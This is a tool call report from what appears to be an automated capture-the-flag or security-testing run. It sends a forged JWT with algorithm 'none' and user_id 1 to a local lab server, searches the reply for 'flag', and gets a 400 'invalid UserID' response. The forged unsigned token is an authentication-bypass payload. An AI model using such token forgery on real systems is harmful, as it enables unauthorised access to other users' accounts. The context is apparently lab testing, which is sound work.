# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-1
- **Identifier**: jwt_alg_none_user_id_1_test_on
- **Call ID**: 3ELc8Xnz5n86PTkMzH5m6iF8BzM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxLCJ1c2VyX3R5cGUiOiJjdXN0b21lciJ9.; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahgMQg.md8AzbzUB5ieIL_Stqj2zi9WV_c'
https: auto
keyword: flag
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32793/dashboard
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32793/dashboard)
[info] request packet (377 bytes):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32793
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxLCJ1c2VyX3R5cGUiOiJjdXN0b21lciJ9.; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahgMQg.md8AzbzUB5ieIL_Stqj2zi9WV_c


[info] remote 127.0.0.1:32793 is open
[info] dns: 117ns, connect: 395.715µs, server: 4.642097ms, total: 5.421444ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 43)
[info] request packet [size:377] saved to /home/djx/yakit-projects/temp/http-request-1815410749.txt
[info] response packet [size:297] saved to /home/djx/yakit-projects/temp/http-response-3291951291.txt
[info] response packet (297 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Thu, 28 May 2026 09:38:51 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 43

Authentication Token has an invalid UserID.
[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
